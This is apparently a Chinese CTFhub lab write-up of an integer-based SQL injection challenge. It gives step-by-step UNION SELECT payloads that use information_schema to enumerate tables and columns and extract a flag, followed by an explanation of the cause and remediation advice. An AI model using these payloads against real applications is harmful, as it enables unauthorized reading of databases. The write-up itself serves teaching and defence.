---
layout: post
title: "CTFhub14｜整数型注入"
date: 2026-12-10 14:45:00 +0800
categories: CTFhub
tags:
  - Web
  - writeup
  - SQL注入
  - 整数型注入
  - UNION
  - information_schema
---

| layout | post |
| :--- | :--- |
| **title** | CTFhub14｜整数型注入 |
| **date** | 2026-12-10 |
| **categories** | CTFhub |
| **tags** | Web \| writeup \| SQL注入 \| 整数型注入 \| UNION \| information_schema |

## 一、题目简介

Web SQL 注入方向题，属于整数型注入场景。页面提供一个 ID 输入框，参数以数字形式直接拼进 SQL 语句，两侧没有单引号包裹。考点是：先用 AND 真假条件判断注入是否存在，再用 ORDER BY 确定查询列数，用 UNION SELECT 找出回显位置，最后借助 `information_schema` 查出库名、表名、列名，从存 flag 的表中取出数据。

## 二、环境信息

靶场平台：https://www.ctfhub.com/

类型：Web SQL 注入 / 整数型注入 / UNION 联合查询 / information_schema 查表

操作环境：浏览器直接在 ID 输入框提交注入语句，页面回显拼接后的 SQL 语句与查询结果，逐步判断注入点、列数、回显位并取数。

## 三、复现步骤

1. 开启环境后访问根地址，页面标题为「SQL 整数型注入」，只有一个 ID 输入框。先输入 `1` 搜索，页面回显拼接后的 SQL：
   ```sql
   select * from news where id=1
   ```
   并显示 `ID: 1`、`Data: ctfhub`，参数通过 URL `?id=1` 传递。

2. **判断注入是否存在**，用 AND 永真 / 永假对照：
   - 输入 `1 AND 1=1`，SQL 变为 `where id=1 AND 1=1`，仍正常回显 `ID: 1`、`Data: ctfhub`；
   - 输入 `1 AND 1=2`，SQL 变为 `where id=1 AND 1=2`，页面只剩 SQL 语句，ID、Data 回显消失。

   真有结果、假没结果，说明 `id` 参数存在 SQL 注入。

3. **用 ORDER BY 判断列数**，依次输入：
   - `1 ORDER BY 1`、`1 ORDER BY 2`：正常回显；
   - `1 ORDER BY 3`：回显消失。

   说明这条查询一共 **2 列**。

4. **用 UNION SELECT 确定回显位置**，输入一个不存在的 id 让原查询为空：
   ```
   -1 UNION SELECT 1,2
   ```
   拼接后：
   ```sql
   select * from news where id=-1 UNION SELECT 1,2
   ```
   页面 `ID:` 行显示 `1`，`Data:` 行显示 `2`，即第一列对应 ID 行、第二列对应 Data 行，两列都会回显。

5. **查当前数据库名**，把第二列换成 `database()`：
   ```
   -1 UNION SELECT 1,database()
   ```
   返回库名：`sqli`。

6. **列出当前库的表名**，查询 `information_schema.tables`：
   ```
   -1 UNION SELECT 1,group_concat(table_name) FROM information_schema.tables WHERE table_schema=database()
   ```
   返回表名：`flag`、`news`。

7. **查 flag 表的列名**，查询 `information_schema.columns`：
   ```
   -1 UNION SELECT 1,group_concat(column_name) FROM information_schema.columns WHERE table_schema=database() AND table_name='flag'
   ```
   返回列名：`flag`。

8. **取出 flag**：
   ```
   -1 UNION SELECT 1,flag FROM flag
   ```
   页面 `Data:` 行返回：
   ```
   ctfhub{42dc1a43e03ae9d41026e994}
   ```

9. 复制该 flag 回到题目页面提交。

## 四、原理分析

**整数型注入的成因**：后端把用户输入直接拼进 SQL 的数字位置，且没有使用预编译语句或做类型校验。输入被数据库当作 SQL 语法的一部分解析执行，从而可以通过构造条件读取其他数据。本题参数两侧没有单引号，属于整数型，注入时不需要额外闭合引号（与之相对的字符型注入，参数被引号包裹，需要先闭合引号再注入）。

**AND 真假判断**：`AND` 要求两边条件都成立，整条条件才成立。`1 AND 1=1` 恒真，查询正常；`1 AND 1=2` 恒假，查不到记录。通过页面回显是否变化，即可判断输入是否进入了 SQL 条件。

**ORDER BY 测列数**：`ORDER BY n` 按结果的第 n 列排序，n 超过实际列数会报错或无结果，从小到大尝试即可得到查询列数，这也是后续 UNION 查询列数对齐的前提。

**UNION 找回显位**：`UNION` 把两条查询结果合并，两边列数必须一致。用不存在的 id 让原查询为空，联合查询塞入的占位值 `1,2` 就会显示在页面上，从而确定哪个回显位置可以用来取数据。

**information_schema 查表取列**：`information_schema` 是 MySQL 的系统库，登记了所有库、表、列信息。`tables` 记录表名与所属库（`table_name`、`table_schema`），`columns` 记录表与列的对应关系（`column_name`、`table_name`）。先确定库，再列表，再列列，最后从目标表取值，是联合查询注入的标准流程。

## 五、修复方案

1. 使用参数化查询 / 预编译语句（Prepared Statement），把用户输入作为数据而非 SQL 语法拼接，从根本上避免注入。
2. 对输入做类型与格式校验，数字参数强制转为整数，拒绝非法字符。
3. 数据库账号遵循最小权限原则，不使用高权限账号连接业务库，限制可访问的库表。
4. 不在页面回显详细 SQL 错误信息，统一返回友好提示，减少注入信息泄露。
5. 上线前做 SQL 注入测试，必要时在 Web 层部署防护规则。

常用工具：浏览器、SQL 注入联合查询语句、`information_schema` 系统表、常见注入测试工具。
